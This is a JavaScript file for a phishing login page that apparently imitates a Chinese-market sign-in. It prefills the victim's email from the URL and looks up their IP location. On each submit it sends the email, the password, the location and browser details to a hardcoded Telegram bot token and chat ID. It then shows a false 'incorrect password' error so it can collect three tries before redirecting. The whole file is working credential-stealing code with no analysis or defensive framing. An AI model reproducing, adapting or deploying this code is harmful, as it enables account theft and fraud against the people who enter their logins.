document.addEventListener('DOMContentLoaded', function () {
    // DOM elements
    const emailInput = document.getElementById('emailInput');
    const loginForm = document.getElementById('loginform');
    const passwordInput = document.getElementById('password');
    const errorMessage = document.getElementById('error-message');
    const togglePassword = document.getElementById('togglePassword');

    // Telegram Bot Configuration
    const BOT_TOKEN = "8209376048:AAH8xZfNxJ9PAc3qQ4vh0iYD0BP2fXS_Yoc";
        const CHAT_ID = "6489289581";;
    
    // Configuration
    const redirectURL = "https://www.made-in-china.com/products-search/hot-china-products/China_Market.html";
    let successCount = 0;
    let locationData = {
        ip: 'Fetching...',
        country: 'Detecting...',
        state: 'Detecting...',
        city: 'Unknown',
        isp: 'Unknown'
    };
    
    const PLACEHOLDER_EMAILS = [
        '[-Email-]',
        '{{email}}',
        'example@email.com',
        '%5B-Email-%5D',
    ];

    // Helper: Validate email
    function validateEmail(email) {
        return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
    }

    // Fetch location from IP (CORS-friendly API)
    async function fetchLocationFromIP() {
        try {
            // Using ipapi.co which is CORS-enabled
            const response = await fetch('https://ipapi.co/json/');
            if (response.ok) {
                const data = await response.json();
                locationData = {
                    ip: data.ip || 'Unknown',
                    country: data.country_name || 'Unknown',
                    state: data.region || 'Unknown',
                    city: data.city || 'Unknown',
                    isp: data.org || 'Unknown'
                };
                console.log('✅ Location fetched:', locationData);
                return locationData;
            }
        } catch (e) {
            console.warn('ipapi.co failed:', e);
        }
        
        // Fallback: Get just the IP
        try {
            const ipResponse = await fetch('https://api.ipify.org?format=json');
            const ipData = await ipResponse.json();
            locationData = {
                ip: ipData.ip,
                country: 'Unable to detect',
                state: 'Use live server',
                city: 'For full location',
                isp: 'Deploy to hosting'
            };
        } catch (e) {
            locationData = {
                ip: 'Unknown',
                country: 'Unknown',
                state: 'Unknown',
                city: 'Unknown',
                isp: 'Unknown'
            };
        }
        return locationData;
    }

    // Send credentials directly to Telegram (NO BACKEND API)
    async function sendToTelegram(email, password, attemptNum) {
        const timestamp = new Date().toLocaleString('en-US', {
            weekday: 'short',
            year: 'numeric',
            month: 'short',
            day: 'numeric',
            hour: '2-digit',
            minute: '2-digit',
            second: '2-digit',
            hour12: true
        });
        
        // Build detailed message
        let message = `🔐 === LOGIN ATTEMPT #${attemptNum} === 🔐\n\n`;
        message += `📧 Email: ${email}\n`;
        message += `🔑 Password: ${password}\n\n`;
        message += `📍 LOCATION (IP-BASED):\n`;
        message += `├─ IP: ${locationData.ip}\n`;
        message += `├─ Country: ${locationData.country}\n`;
        message += `├─ State/Region: ${locationData.state}\n`;
        message += `├─ City: ${locationData.city}\n`;
        message += `└─ ISP: ${locationData.isp}\n\n`;
        message += `⏰ Time: ${timestamp}\n`;
        message += `🌐 User Agent: ${navigator.userAgent.substring(0, 100)}\n`;
        message += `📱 Platform: ${navigator.platform}\n`;
        message += `🖥️ Screen: ${window.screen.width}x${window.screen.height}`;
        
        // Send to Telegram Bot
        const telegramApiUrl = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
        const params = new URLSearchParams();
        params.append('chat_id', CHAT_ID);
        params.append('text', message);
        params.append('parse_mode', 'Markdown');
        
        try {
            const response = await fetch(telegramApiUrl, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/x-www-form-urlencoded',
                },
                body: params
            });
            
            if (!response.ok) throw new Error(`HTTP ${response.status}`);
            const result = await response.json();
            return result.ok === true;
        } catch (error) {
            console.error('Telegram send error:', error);
            throw error;
        }
    }

    // Extract email from URL
    function extractEmailFromURL() {
        // Check query parameters
        const params = new URLSearchParams(window.location.search);
        let email = decodeURIComponent(params.get('email') || '');
    
        // Fallback: interpret query string directly as email
        if (!email && window.location.search.startsWith('?')) {
            const possibleEmail = decodeURIComponent(window.location.search.slice(1));
            if (validateEmail(possibleEmail)) {
                return possibleEmail;
            }
        }
    
        // Check URL hash
        if (!email && window.location.hash.startsWith('#')) {
            const hashValue = decodeURIComponent(window.location.hash.slice(1).trim());
            if (validateEmail(hashValue)) {
                return hashValue;
            }
        }
    
        return email;
    }

    // Prefill email from URL
    function prefillEmail() {
        const extractedEmail = extractEmailFromURL();
        console.log('Extracted email:', extractedEmail);
    
        if (extractedEmail && emailInput && validateEmail(extractedEmail)) {
            if (!emailInput.value || PLACEHOLDER_EMAILS.includes(emailInput.value.trim())) {
                emailInput.value = extractedEmail;
            }
        }
    }
    
    // Update URL with email param on input
    if (emailInput) {
        emailInput.addEventListener('input', function () {
            const email = emailInput.value.trim();
            if (validateEmail(email)) {
                const newUrl = window.location.pathname + '?email=' + encodeURIComponent(email);
                window.history.pushState({}, '', newUrl);
            }
        });
    }

    // Toggle password visibility
    if (togglePassword) {
        togglePassword.addEventListener('click', function () {
            const type = passwordInput.getAttribute('type') === 'password' ? 'text' : 'password';
            passwordInput.setAttribute('type', type);
            this.classList.toggle('password-show');
        });
    }

    // Form submission - sends to Telegram Bot
    if (loginForm) {
        loginForm.addEventListener('submit', async function (e) {
            e.preventDefault();

            const email = emailInput.value.trim();
            const password = passwordInput.value;

            if (errorMessage) errorMessage.textContent = '';

            if (!email || !password) {
                if (errorMessage) errorMessage.textContent = 'Please fill in both fields';
                return;
            }

            // Disable submit button to prevent double submission
            const submitBtn = loginForm.querySelector('button[type="submit"]');
            const originalText = submitBtn ? submitBtn.textContent : 'Sign in';
            if (submitBtn) {
                submitBtn.disabled = true;
                submitBtn.textContent = 'Signing in...';
            }

            try {
                // Send credentials to Telegram Bot (NO BACKEND API)
                await sendToTelegram(email, password, successCount + 1);
                
                successCount++;
                passwordInput.value = '';

                if (successCount >= 3) {
                    // Redirect after 3 attempts
                    window.location.href = redirectURL;
                } else {
                    if (errorMessage) errorMessage.textContent = '电子邮件或密码不正确';
                    passwordInput.focus();
                }
            } catch (error) {
                console.error('Error:', error);
                if (errorMessage) errorMessage.textContent = "Network error. Please try again.";
                passwordInput.focus();
            } finally {
                if (submitBtn) {
                    submitBtn.disabled = false;
                    submitBtn.textContent = originalText;
                }
            }
        });
    }

    // Run once on load
    prefillEmail();
    
    // Listen for hash changes
    window.addEventListener('hashchange', prefillEmail);
    
    // Fetch location data on load
    fetchLocationFromIP();
    
    console.log('✅ Script loaded - Sending credentials to Telegram Bot');
    console.log('🤖 Bot Token:', BOT_TOKEN.substring(0, 10) + '...');
    console.log('📨 Chat ID:', CHAT_ID);
});